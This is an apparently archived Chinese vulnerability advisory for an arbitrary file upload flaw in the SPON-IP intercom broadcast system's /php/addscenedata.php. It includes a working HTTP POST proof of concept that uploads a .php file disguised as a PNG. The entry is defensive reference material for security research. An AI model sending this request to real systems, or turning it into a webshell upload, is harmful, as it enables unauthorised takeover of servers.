---
title: 世邦通信SPON-IP网络对讲广播系统 /php/addscenedata.php 文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: ''
product: 世邦通信SPON-IP
published: '2024-10-12'
poc: Public
language: http
source: https://gobysec.net/updates#SPON-IP
biupoc_url: https://poc.biu.life/ti/ccyi72qts6DmJzkBJfua9q-uKMmm9pIctDl3mKfD8djXhA8I6ZExSR_owVt53ZuM23fn8h1P_hMdXd3RMNuWnpbSC2sGd0epFwMwLV2H_Ai2g0cNkU5grClogQivuPVU9O-GEj1AyeORSwSmR8tC
references: []
---

# 世邦通信SPON-IP网络对讲广播系统 /php/addscenedata.php 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ccyi72qts6DmJzkBJfua9q-uKMmm9pIctDl3mKfD8djXhA8I6ZExSR_owVt53ZuM23fn8h1P_hMdXd3RMNuWnpbSC2sGd0epFwMwLV2H_Ai2g0cNkU5grClogQivuPVU9O-GEj1AyeORSwSmR8tC) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：世邦通信SPON-IP
- **收录日期**：2024-10-12
- **PoC 状态**：Public

## 描述

世邦通信SPON IP网络对讲广播系统采用领先的IPAudio™技术,将音频信号以数据包形式在局域网和广域网上进行传送,是一套纯数字传输系统。spon IP网络对讲广播系统存在任意文件上传漏洞，攻击者可以通过构造特殊请求包上传恶意后门文件，从而获取服务器权限

## PoC

```http
POST /php/addscenedata.php HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 197
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW

------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="upload"; filename="666666.php"
Content-Type: image/png

6666666666666666
------WebKitFormBoundary7MA4YWxkTrZu0gW--
```

独立文件：[`pocs/2024/2024_世邦通信spon-ip网络对讲广播系统-php-addscenedata-php-文件上传漏洞.http`](../../pocs/2024/2024_世邦通信spon-ip网络对讲广播系统-php-addscenedata-php-文件上传漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#SPON-IP
- 无
